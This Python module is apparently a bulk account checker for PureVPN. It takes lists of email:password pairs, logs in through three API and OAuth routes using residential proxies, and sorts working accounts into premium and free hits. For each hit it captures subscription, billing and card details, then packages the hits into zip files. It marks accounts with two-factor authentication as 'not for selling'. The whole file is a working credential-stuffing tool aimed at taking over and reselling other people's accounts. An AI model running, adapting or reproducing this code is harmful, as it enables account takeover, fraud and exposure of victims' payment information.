"""PureVPN checker (requests-only, no browser).

Route (proven dummy 2026-12-15 via Render egress
RESI_PROXY): POST auth.purevpn.com/api/login JSON
{loginId, password} (FusionAuth backend) -> 401 empty
body = wrong credentials, 200/202 = token + user.
Fallback APIs (2026-12-16, from his eyelifter script read
as text only): 1) FusionAuth /api/login, 2) Windows-app
OAuth PKCE via CDN -> /oauth2/userinfo, 3) Web OAuth ->
my.purevpn.com/v2/api/subscription. If one route fails
infra/blocked the next is tried; wrong-password/2FA/429
are terminal (no re-login burn). Full script capture:
plan/code/type, subscription type/id/state, start/next-due,
billing cycle/interval, total price/tax/addons total,
multi-login, service origin, user/ma/billing type, trial
days/dates, expiry reason, canceled/paused/churn, family/
teams/volume flags. NO VPN/proxy password extraction:
only the vpn username already in the login payload and
an honest ProxyCount [0].
Premium = active paid subscription. Credentials via
RESI_PROXY/CHECKER_PROXY only, never free pool.
Passwords/proxy passwords never printed in chat/logs.
"""
from __future__ import annotations

import base64
import hashlib
import os
import re
import secrets
import urllib.parse

import streamcheck as sc

SERVICE = "PureVPN"
EMOJI = "🛡️"
CMD = "purevpn"
TV_CMD = "purevpn"
BULK_CAP = 500
BULK_CONCURRENCY = 8  # rocket 2026-12-15, adaptive gate
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
AUTH = "https://auth.purevpn.com"
API = "https://api.purevpn.com"
# FusionAuth tenant + application are REQUIRED: without them
# every real account returns 401 (proven 2026-12-15; his
# external checker 162 free/4 premium vs our 0 alive).
# With them: 200/202 + user.data.subscription, 404 invalid,
# 242 two-factor required.
TENANT_ID = "9707f41e-21a4-bbc5-dcbc-fdf6b61cc68f"
APPLICATION_ID = "71c2a589-4580-4955-88c1-91e46ebe5933"
WEB = "https://my.purevpn.com"
WEB_CLIENT_ID = "ed1ee674-0a34-4265-b4a1-141b721036eb"
WEB_REDIRECT = WEB + "/v2/api/fusionauth/login"
CDN = "https://d11nlh9luc38sm.cloudfront.net"
WIN_CLIENT_ID = "2e670c11-7775-4be8-b9d7-3e11d31eb53b"
WIN_REDIRECT = ("https://d9d2xy38i5m2k.cloudfront.net"
                "/callbacks/windows-in-app")

parse_purevpn_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_purevpn_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())


def extract_purevpn_code(text):
    return None


def _session():
    return sc.make_session(
        AUTH, "https://www.purevpn.com/",
        proxy=os.environ.get("RESI_PROXY"))


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


_SENSITIVE = {"token", "accesstoken", "access_token",
              "refreshtoken", "refresh_token", "jwt",
              "password", "proxypassword", "proxy_password",
              "email", "mail", "phone", "address", "ip",
              "session", "secret", "apikey", "api_key",
              "accountcode", "hostingid", "connectorid",
              "birthdate", "recoverycodes", "vpnusername",
              "vpnusernames", "proxyservers", "proxyserver",
              "host", "hostname",
              "refreshtokenid", "tokenexpirationinstant",
              "id", "firstname", "lastname", "fullname",
              "_no_subscription", "breachedpasswordstatus"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 4:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            key = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, (dict, list)):
                _flatten(v, key, out, depth + 1)
            elif v not in (None, "", [], {}):
                out[key] = v
    elif isinstance(obj, list):
        for i, v in enumerate(obj[:20]):
            _flatten(v, "%s[%d]" % (prefix, i), out, depth + 1)
    return out


def _extra_fields(*bodies):
    flat = {}
    for b in bodies:
        if isinstance(b, dict):
            flat.update(_flatten(b))
    parts = []
    for k in sorted(flat):
        leaf = k.rsplit(".", 1)[-1].split("[")[0].lower()
        if leaf in _SENSITIVE:
            continue
        v = flat[k]
        if isinstance(v, str) and ("@" in v or
                                   "pointtoserver" in v):
            continue
        if "password" in k.lower():
            continue
        parts.append("%s: %s" % (k, str(v)[:80]))
    return ", ".join(parts[:60]) or None


def _deep(obj, keys):
    return sc.deep(obj, keys)


def _first(bodies, keys):
    for b in bodies:
        v = _deep(b, keys)
        if v not in (None, "", [], {}):
            return v
    return None


def _vpn_username(bodies):
    v = _first(bodies, ("vpnusername", "vpnUsername",
                        "vpn_username", "proxyUsername"))
    if v:
        return v
    lst = _first(bodies, ("vpnusernames",))
    if isinstance(lst, list) and lst:
        return str(lst[0])
    return None


def _subscription_bodies(bodies):
    """Flatten user.data.subscription b2c/b2b items."""
    out = []
    for b in bodies:
        if not isinstance(b, dict):
            continue
        # Web /v2/api/subscription: {"body": [sub, ...]}
        bl = b.get("body")
        if isinstance(bl, dict):
            bl = [bl]
        if isinstance(bl, list) and bl and all(
                isinstance(x, dict) for x in bl):
            def _wrank(x):
                return (str(x.get("state") or "").lower()
                        == "active",
                        str(x.get("expires_at")
                            or x.get("end_date") or ""))
            for item in sorted(bl, key=_wrank, reverse=True):
                d = dict(item)
                po = d.get("plan")
                if isinstance(po, dict):
                    d["planName"] = po.get("name")
                    d.setdefault("plan_code", po.get("code"))
                acct = d.get("account")
                if isinstance(acct, dict):
                    d.setdefault("billingType",
                                 acct.get("billingType"))
                out.append(d)
        # Windows userinfo entity_grants billing_info
        for gr in b.get("entity_grants") or []:
            if isinstance(gr, dict) and isinstance(
                    gr.get("billing_info"), dict):
                out.append(dict(gr["billing_info"]))
        user = b.get("user") if isinstance(b.get("user"), dict) else b
        data = user.get("data") if isinstance(user, dict) else None
        if not isinstance(data, dict):
            continue
        sub = data.get("subscription")
        items = []
        if isinstance(sub, dict):
            for kind in ("b2c", "b2b", "reseller"):
                lst = sub.get(kind)
                if isinstance(lst, list):
                    items += [(kind, i) for i in lst
                              if isinstance(i, dict)]
        elif isinstance(sub, list):
            items = [("b2c", i) for i in sub if isinstance(i, dict)]
        def _rank(pair):
            it = pair[1]
            st = str(it.get("status") or "").lower()
            exp = str(it.get("expiry") or "")
            return (st == "active" and exp > "2026-01-01",
                    st == "active", exp)
        items.sort(key=_rank, reverse=True)
        for kind, item in items:
            d = dict(item)
            d.setdefault("subscriptionKind", kind)
            if data.get("type"):
                d.setdefault("accountType", data.get("type"))
            if data.get("billingType"):
                d.setdefault("billingType", data.get("billingType"))
            out.append(d)
        if not items:
            out.append({"_no_subscription": True,
                        "accountType": data.get("type"),
                        "billingType": data.get("billingType")})
    return out


def build_capture(email, bodies, live_check=None,
                  proxy_test=True):
    bodies = [b for b in bodies if isinstance(b, dict)]
    bodies = _subscription_bodies(bodies) + bodies
    plan = _first(bodies, ("planName", "plan_name", "plan",
                           "packageName", "package",
                           "subscriptionPlan", "productName",
                           "billingCycle", "accountType"))
    status = _first(bodies, ("subscriptionStatus",
                             "subscription_status", "status",
                             "state", "accountStatus"))
    expiry_raw = _first(bodies, ("expiry", "expiryDate", "expiry_date",
                                 "expirationDate", "expiresAt",
                                 "expires_at", "end_date",
                                 "validUntil", "endDate"))
    expiry = sc.fmt_date(expiry_raw) if expiry_raw else None
    days = sc.days_left(expiry) if expiry else None
    status_l = str(status or "").lower()
    if isinstance(plan, dict):
        plan = plan.get("name")
    if plan == "N/A":
        plan = None
    plan_l = str(plan or "").lower()
    paused = _first(bodies, ("is_paused", "isPaused"))
    on_hold = any(w in status_l for w in
                  ("hold", "grace", "paused", "past_due",
                   "payment_failed")) or paused is True or None
    expired = any(w in status_l for w in
                  ("expired", "cancelled", "canceled",
                   "ended", "lapsed")) or (
                      days is not None and days < 0) or None
    active = status_l in ("active", "paid", "premium",
                          "subscribed") or (
                              days is not None and days >= 0
                              and plan_l not in ("", "free"))
    no_sub = any(isinstance(b, dict) and b.get("_no_subscription")
                 for b in bodies)
    if no_sub and not active:
        is_premium = False
        plan = "Free"
    elif plan_l in ("free", "trial") and not active:
        is_premium = False
    elif expired and not active:
        is_premium = False
    elif active or (plan and plan_l not in ("free",)):
        is_premium = True
    elif status or plan:
        is_premium = False
    else:
        is_premium = None
    twofa_raw = _first(bodies, ("twoFactorEnabled","two_factor_enabled","twofa","twoFa","mfaEnabled","mfa_enabled"))
    _tf = _first(bodies, ("twoFactor",))
    _methods = []
    if isinstance(_tf, dict):
        _methods = _tf.get("methods") or []
    elif isinstance(_tf, list):
        _methods = _tf
    twofa = True if (twofa_raw is True or str(twofa_raw).lower() in ("true","yes","enabled","1") or len(_methods) > 0) else None
    country_raw = _first(bodies, ("country", "countryCode",
                                  "country_code", "billingCountry",
                                  "location"))
    p_user = _vpn_username(bodies)
    addons_raw = _first(bodies, ("addons", "addOns", "add_ons",
                                 "addonsPurchased"))
    if isinstance(addons_raw, list):
        addons_raw = ", ".join(
            str(a.get("slug") or a.get("name") or a)
            if isinstance(a, dict) else str(a)
            for a in addons_raw) or None
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else
                       "Plan unknown"),
        "plan": plan,
        "subscription_status": status,
        "is_premium": is_premium,
        "plan_active": True if active else (
            False if expired else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry,
        "next_payment_date": sc.fmt_date(_first(
            bodies, ("nextBillingDate", "nextPaymentDate",
                     "next_due_date", "renewalDate"))),
        "start_date": sc.fmt_date(_first(
            bodies, ("start_date", "startDate"))),
        "plan_code": _first(bodies, ("plan_code", "planCode",
                                     "identifier")),
        "plan_type": _first(bodies, ("plan_type", "planType")),
        "subscription_type": _first(
            bodies, ("subscription_type", "subscriptionType")),
        "subscription_id": _first(
            bodies, ("subscription_id", "subscriptionId")),
        "billing_cycle": _first(
            bodies, ("billingCycle", "billing_cycle", "type")),
        "billing_interval": _first(
            bodies, ("billing_interval_length",
                     "billingInterval")),
        "billing_type": _first(bodies, ("billingType",)),
        "account_type": _first(bodies, ("accountType",)),
        "user_type": _first(bodies, ("user_type", "userType")),
        "ma_type": _first(bodies, ("maType",)),
        "service_origin": _first(
            bodies, ("service_origin", "serviceOrigin")),
        "total_price": _first(bodies, ("total_price",)),
        "tax": _first(bodies, ("tax",)),
        "addons_total": _first(
            bodies, ("add_ons_total_price", "addonsTotal")),
        "multi_login": _first(bodies, ("multi_login",)),
        "trial_days": _first(bodies, ("trial_days",)),
        "trial_started": sc.fmt_date(_first(
            bodies, ("trial_started_at",))),
        "trial_ends": sc.fmt_date(_first(
            bodies, ("trial_ends_at",))),
        "expiry_reason": _first(
            bodies, ("expiryReason", "expiry_reason",
                     "expiration_reason")),
        "canceled_at": sc.fmt_date(_first(
            bodies, ("canceled_at", "cancelled_at"))),
        "paused": paused,
        "churn": _first(bodies, ("is_about_to_churn",)),
        "has_family": _first(bodies, ("hasFamilyPlan",)),
        "has_teams": _first(bodies, ("hasPureTeams",)),
        "has_volume": _first(bodies, ("hasVolumePlan",)),
        "family_eligibility": _first(
            bodies, ("familyPlanEligibility",)),
        "max_upgrade": _first(bodies, ("max_upgrade",)),
        "days_left": days,
        "auto_renew": _first(bodies, ("autoRenew",
                                      "auto_renew",
                                      "isAutoRenew")),
        "on_hold": on_hold,
        "twofa": twofa,
        "expired": expired,
        "trial": _first(bodies, ("isTrial", "is_trial",
                                 "trial", "inTrial")),
        "price": _first(bodies, ("price", "total_price",
                                 "amount", "planPrice",
                                 "billingAmount")),
        "currency": _first(bodies, ("currency",
                                    "currencyCode")),
        "payment_method": _first(bodies, ("paymentMethod",
                                          "payment_method",
                                          "payment_gateway",
                                          "paymentType",
                                          "paymentGateway")),
        "card_brand": _first(bodies, ("cardBrand", "brand",
                                      "cardType")),
        "card_last4": _first(bodies, ("last4", "cardLast4",
                                      "lastFour")),
        "devices_count": _first(bodies, ("devicesCount",
                                         "deviceCount",
                                         "maxDevices",
                                         "connections",
                                         "simultaneousConnections")),
        "dedicated_ip": _first(bodies, ("dedicatedIp",
                                        "dedicated_ip",
                                        "dedicatedIP")),
        "port_forwarding": _first(bodies, ("portForwarding",
                                           "port_forwarding")),
        "addons": addons_raw,
        "proxy_username": p_user,
        "proxy_count": 0 if p_user else None,
        "username": _first(bodies, ("username", "name",
                                    "fullName", "displayName")),
        "email_masked": sc.mask_email(email),
        "email_verified": _first(bodies, ("emailVerified",
                                          "verified",
                                          "isVerified")),
        "country": sc.country_label(country_raw)
        if country_raw else None,
        "member_since": sc.fmt_date(_first(
            bodies, ("createdAt", "memberSince",
                     "registrationDate", "joinDate",
                     "insertInstant"))),
        "account_id": _first(bodies, ("userId", "user_id",
                                      "accountId", "id")),
        "extra_fields": _extra_fields(*bodies),
        "login_route": _first(bodies, ("_route",)) or "auth.purevpn.com/api/login mail:pass",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}


_CAPTURE_PATHS = ((AUTH, "/oauth2/userinfo"),)


def _check_primary(email, password, session=None):
    s = session or _session()
    try:
        resp = sc.request(
            s, "post", AUTH + "/api/login",
            json={"loginId": email, "password": password,
                  "applicationId": APPLICATION_ID},
            headers={"X-FusionAuth-TenantId": TENANT_ID},
            timeout=25)
    except Exception as exc:
        name = type(exc).__name__.lower()
        verdict = ("network_timeout" if "timeout" in name
                   else "network_error")
        return _fail(verdict,
                     "PureVPN login network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    if status in (401, 404):
        return _fail("wrong_password",
                     "PureVPN email/password doesn't match.",
                     email)
    if status == 242:
        cap = build_capture(email, [sc.resp_json(resp) or {}],
                            live_check="login ok; 2FA required",
                            proxy_test=False)
        cap["twofa"] = True
        return {"alive": True, "verdict": "twofa",
                "detail": "PureVPN 2FA enabled - not for selling.",
                "email": email, "capture": cap, "token": None}
    if status == 429:
        return _fail("rate_limited",
                     "PureVPN rate-limited login (429).", email)
    if status not in (200, 202):
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "PureVPN login HTTP %s." % status, email)
    body = sc.resp_json(resp)
    if _first([body], ("twoFactorId", "two_factor_id")):
        cap = build_capture(email, [body], live_check="login ok; 2FA required", proxy_test=False)
        cap["twofa"] = True
        return {"alive": True, "verdict": "twofa", "detail": "PureVPN 2FA enabled - not for selling.", "email": email, "capture": cap, "token": None}
    token = _first([body], ("token", "accessToken",
                            "access_token", "jwt"))
    bodies = [body]
    notes = ["login ok"]
    if token:
        headers = {"Authorization": "Bearer %s" % token}
        for base, path in _CAPTURE_PATHS:
            try:
                r = sc.request(s, "get", base + path,
                               headers=headers, timeout=15)
                if r.status_code == 200:
                    b = sc.resp_json(r)
                    if b:
                        bodies.append(b)
                        notes.append(path + " ok")
            except Exception:
                continue
    cap = build_capture(email, bodies,
                        live_check="; ".join(notes))
    if cap.get("twofa"):
        return {"alive": True, "verdict": "twofa",
                "detail": "PureVPN 2FA enabled - not for selling.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "PureVPN login ok.", "email": email,
            "capture": cap, "token": None}


# --- Fallback APIs (script routes, own implementation) ---
_TERMINAL = ("wrong_password", "twofa", "rate_limited",
             "captcha")


def _route_result(email, bodies, route, note):
    for b in bodies:
        if isinstance(b, dict):
            b.setdefault("_route", route)
    cap = build_capture(email, bodies, live_check=note,
                        proxy_test=False)
    if cap.get("twofa"):
        return {"alive": True, "verdict": "twofa",
                "detail": "PureVPN 2FA enabled - not for selling.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "PureVPN login ok (%s)." % route,
            "email": email, "capture": cap, "token": None}


def _oauth_form(email, password, client_id, redirect,
                challenge="", state=""):
    return {
        "captcha_token": "", "client_id": client_id,
        "code_challenge": challenge,
        "code_challenge_method": "S256" if challenge else "",
        "metaData.device.name": "Windows Chrome",
        "metaData.device.type": "BROWSER",
        "nonce": "", "pendingIdPLinkId": "",
        "redirect_uri": redirect, "response_mode": "",
        "response_type": "code",
        "scope": "offline_access" if challenge else "",
        "state": state, "tenantId": TENANT_ID,
        "timezone": "Asia/Jerusalem", "user_code": "",
        "showPasswordField": "true",
        "loginId": email, "password": password}


def _grant_code(session, resp, base):
    """Follow redirects (max 8) hunting grant_code/code."""
    cur = resp
    for _ in range(8):
        text = cur.text or ""
        if "Invalid login credentials" in text or re.search(
                r"invalid[^<]{0,40}(credential|password|"
                r"username|login)", text, re.I):
            return None, "wrong_password"
        if "Additional fields are required" in text:
            return None, "wrong_password"
        if cur.status_code == 429 or "Too many requests" in text:
            return None, "rate_limited"
        m = re.search(r"grant_code\s*:\s*['\"]([^'\"]+)", text)
        if m:
            return m.group(1), None
        loc = cur.headers.get("location", "") \
            if hasattr(cur, "headers") else ""
        if loc:
            q = urllib.parse.parse_qs(
                urllib.parse.urlparse(loc).query)
            for k in ("grant_code", "code"):
                if q.get(k):
                    return q[k][0], None
            low = loc.lower()
            if any(w in low for w in
                   ("two-factor", "second-factor", "/mfa")):
                return None, "twofa"
        if cur.status_code not in (301, 302, 303, 307, 308) \
                or not loc:
            return None, None
        url = loc if loc.startswith("http") else \
            urllib.parse.urljoin(base, loc)
        try:
            cur = sc.request(session, "get", url,
                             headers={"referer": base + "/"},
                             timeout=12, allow_redirects=False)
        except Exception:
            return None, "network_error"
    return None, None


def _check_win(email, password):
    """Windows-app OAuth PKCE via CDN -> userinfo."""
    s = sc.make_session(CDN, CDN + "/",
                        proxy=os.environ.get("RESI_PROXY"))
    verifier = base64.urlsafe_b64encode(
        secrets.token_bytes(32)).rstrip(b"=").decode()
    challenge = base64.urlsafe_b64encode(hashlib.sha256(
        verifier.encode()).digest()).rstrip(b"=").decode()
    try:
        resp = sc.request(
            s, "post", CDN + "/oauth2/authorize",
            data=_oauth_form(email, password, WIN_CLIENT_ID,
                             WIN_REDIRECT, challenge,
                             secrets.token_hex(6).upper()),
            headers={"accept": "text/html,*/*;q=0.8",
                     "content-type":
                     "application/x-www-form-urlencoded",
                     "origin": CDN, "referer": CDN + "/"},
            timeout=12, allow_redirects=False)
    except Exception as exc:
        return _fail("network_timeout"
                     if "timeout" in type(exc).__name__.lower()
                     else "network_error",
                     "PureVPN win route network error.", email)
    code, verdict = _grant_code(s, resp, CDN)
    if verdict == "wrong_password":
        return _fail(verdict,
                     "PureVPN email/password doesn't match.",
                     email)
    if verdict:
        return _fail(verdict, "PureVPN win route %s." % verdict,
                     email)
    if not code:
        cls = sc.classify_error(SERVICE, resp.status_code,
                                resp.text or "") \
            if resp.status_code in (403, 429) else None
        return _fail(cls[0] if cls else "login_rejected",
                     "PureVPN win route no grant code (HTTP %s)."
                     % resp.status_code, email)
    try:
        tr = sc.request(
            s, "post", CDN + "/oauth2/token",
            data={"grant_type": "authorization_code",
                  "client_id": WIN_CLIENT_ID, "code": code,
                  "redirect_uri": WIN_REDIRECT,
                  "code_verifier": verifier},
            headers={"accept": "application/json",
                     "content-type":
                     "application/x-www-form-urlencoded",
                     "origin": CDN, "referer": CDN + "/"},
            timeout=12, allow_redirects=False)
        tokens = sc.resp_json(tr)
        access = tokens.get("access_token")
        if tr.status_code != 200 or not access:
            return _fail("login_rejected",
                         "PureVPN win token HTTP %s."
                         % tr.status_code, email)
        ur = sc.request(
            s, "get", CDN + "/oauth2/userinfo",
            headers={"authorization": "Bearer " + access,
                     "accept": "application/json"}, timeout=12)
    except Exception:
        return _fail("network_error",
                     "PureVPN win token/userinfo network error.",
                     email)
    if ur.status_code == 429:
        return _fail("rate_limited",
                     "PureVPN rate-limited (429).", email)
    if ur.status_code != 200:
        return _fail("login_rejected",
                     "PureVPN userinfo HTTP %s."
                     % ur.status_code, email)
    return _route_result(email, [sc.resp_json(ur)],
                         "windows-app oauth userinfo",
                         "login ok (win userinfo)")


def _check_web(email, password):
    """Web OAuth -> my.purevpn subscription capture."""
    s = sc.make_session(AUTH, WEB + "/",
                        proxy=os.environ.get("RESI_PROXY"))
    for warm in (WEB + "/v2/",
                 AUTH + "/oauth2/authorize?client_id=" +
                 WEB_CLIENT_ID + "&response_type=code"
                 "&redirect_uri=" +
                 urllib.parse.quote(WEB_REDIRECT, safe="")):
        try:
            sc.request(s, "get", warm, timeout=10)
        except Exception:
            pass
    try:
        resp = sc.request(
            s, "post", AUTH + "/oauth2/authorize",
            data=_oauth_form(email, password, WEB_CLIENT_ID,
                             WEB_REDIRECT),
            headers={"accept": "text/html,*/*;q=0.8",
                     "content-type":
                     "application/x-www-form-urlencoded",
                     "origin": AUTH, "referer": AUTH + "/"},
            timeout=12, allow_redirects=False)
    except Exception as exc:
        return _fail("network_timeout"
                     if "timeout" in type(exc).__name__.lower()
                     else "network_error",
                     "PureVPN web route network error.", email)
    code, verdict = _grant_code(s, resp, AUTH)
    if verdict == "wrong_password":
        return _fail(verdict,
                     "PureVPN email/password doesn't match.",
                     email)
    if verdict:
        return _fail(verdict, "PureVPN web route %s." % verdict,
                     email)
    if not code:
        cls = sc.classify_error(SERVICE, resp.status_code,
                                resp.text or "") \
            if resp.status_code in (403, 429) else None
        return _fail(cls[0] if cls else "login_rejected",
                     "PureVPN web route no code (HTTP %s)."
                     % resp.status_code, email)
    try:
        cb = sc.request(
            s, "get", WEB_REDIRECT + "?code=" +
            urllib.parse.quote(code) +
            "&locale=en_IN&userState=Authenticated",
            headers={"accept": "text/html,*/*;q=0.8",
                     "referer": AUTH + "/"},
            timeout=12, allow_redirects=True)
        fa = None
        try:
            fa = s.cookies.get("fa_token")
        except Exception:
            pass
        if not fa:
            for c in getattr(s, "cookies", []) or []:
                if getattr(c, "name", None) == "fa_token":
                    fa = c.value
                    break
        if not fa:
            cls = sc.classify_error(SERVICE, cb.status_code,
                                    cb.text or "")
            return _fail(cls[0] if cls else "login_rejected",
                         "PureVPN web callback no session "
                         "(HTTP %s)." % cb.status_code, email)
        sub = sc.request(
            s, "post", WEB + "/v2/api/subscription", data="",
            headers={"authorization": "Bearer " + fa,
                     "accept": "application/json",
                     "content-type":
                     "application/x-www-form-urlencoded",
                     "origin": WEB,
                     "referer": WEB + "/v2/dashboard/"
                     "subscriptions"},
            timeout=12, allow_redirects=False)
    except Exception:
        return _fail("network_error",
                     "PureVPN web subscription network error.",
                     email)
    if sub.status_code == 429:
        return _fail("rate_limited",
                     "PureVPN rate-limited (429).", email)
    if sub.status_code != 200:
        cls = sc.classify_error(SERVICE, sub.status_code,
                                sub.text or "")
        return _fail(cls[0] if cls else "login_rejected",
                     "PureVPN subscription HTTP %s."
                     % sub.status_code, email)
    body = sc.resp_json(sub)
    if not body:
        try:
            raw = sub.json()
            body = {"body": raw} if isinstance(raw, list) else {}
        except Exception:
            body = {}
    return _route_result(email, [body],
                         "web oauth /v2/api/subscription",
                         "login ok (web subscription)")


def check_purevpn_account(email, password, session=None):
    """API chain: FusionAuth -> Windows app -> Web.
    Fallback only on infra/blocked/rejected or plan-unknown
    alive; wrong-password/2FA/429/captcha are terminal."""
    result = _check_primary(email, password, session=session)
    if result.get("verdict") in _TERMINAL:
        return result
    if result.get("alive") and \
            result.get("capture", {}).get("is_premium") \
            is not None:
        return result
    for route in (_check_win, _check_web):
        try:
            alt = route(email, password)
        except Exception:
            continue
        if alt.get("verdict") in _TERMINAL and \
                not result.get("alive"):
            return alt
        if alt.get("alive"):
            if not result.get("alive") or \
                    alt.get("capture", {}).get("is_premium") \
                    is not None:
                return alt
            result = alt
    return result


def check_purevpn_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "PureVPN cookie check not supported; "
                 "use mail:pass.")


def try_purevpn_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "PureVPN has no TV code login."}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Expired", "expired"),
    ("2FA", "twofa"),
    ("Trial", "trial"), ("Price", "price"),
    ("Currency", "currency"), ("Payment", "payment_method"),
    ("Card brand", "card_brand"), ("Card last4", "card_last4"),
    ("Devices", "devices_count"),
    ("Dedicated IP", "dedicated_ip"),
    ("Port forwarding", "port_forwarding"),
    ("Add-ons", "addons"),
    ("Plan code", "plan_code"), ("Plan type", "plan_type"),
    ("Subscription type", "subscription_type"),
    ("Subscription ID", "subscription_id"),
    ("Start date", "start_date"),
    ("Billing cycle", "billing_cycle"),
    ("Billing interval", "billing_interval"),
    ("Billing type", "billing_type"),
    ("Account type", "account_type"),
    ("User type", "user_type"), ("MA type", "ma_type"),
    ("Service origin", "service_origin"),
    ("Total price", "total_price"), ("Tax", "tax"),
    ("Add-ons total", "addons_total"),
    ("Multi-login", "multi_login"),
    ("Trial days", "trial_days"),
    ("Trial started", "trial_started"),
    ("Trial ends", "trial_ends"),
    ("Expiry reason", "expiry_reason"),
    ("Canceled at", "canceled_at"), ("Paused", "paused"),
    ("About to churn", "churn"),
    ("Family plan", "has_family"), ("Teams", "has_teams"),
    ("Volume plan", "has_volume"),
    ("Family eligibility", "family_eligibility"),
    ("Max upgrade", "max_upgrade"),
    ("Proxy username", "proxy_username"),
    ("Proxy count", "proxy_count"),
    ("Username", "username"), ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Member since", "member_since"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "trial", "price",
            "currency", "payment_method", "card_brand",
            "card_last4", "dedicated_ip", "port_forwarding",
            "addons"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "subscription_status",
      "is_premium", "plan_active", "expiry",
      "next_payment_date", "days_left", "auto_renew",
      "on_hold", "expired", "trial", "price", "currency",
      "plan_code", "plan_type", "subscription_type",
      "subscription_id", "start_date", "billing_cycle",
      "billing_interval", "total_price", "tax",
      "trial_days", "trial_started", "trial_ends",
      "expiry_reason", "canceled_at", "paused", "churn",
      "has_family", "has_teams", "has_volume",
      "family_eligibility", "max_upgrade")),
    ("Payment", "card", "💳",
     ("payment_method", "card_brand", "card_last4")),
    ("Proxy", "shield", "🛡️",
     ("proxy_username", "proxy_count",
      "dedicated_ip", "port_forwarding", "addons",
      "addons_total", "multi_login", "devices_count")),
    ("Account", "user", "👤",
     ("username", "email_masked", "email_verified",
      "country", "member_since", "billing_type",
      "account_type", "user_type", "ma_type",
      "service_origin", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    """mail:pass | capture + honest ProxyCount [0] (no
    VPN/proxy password extraction)."""
    cap = cap or {}
    line = sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
    if cap.get("proxy_username"):
        line = line + "\nProxyCount [0]"
    return line


def format_purevpn_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_purevpn_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_purevpn_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, elapsed_s=None,
                            last_hits=None, bad=None, errors=None,
                            on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_purevpn_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
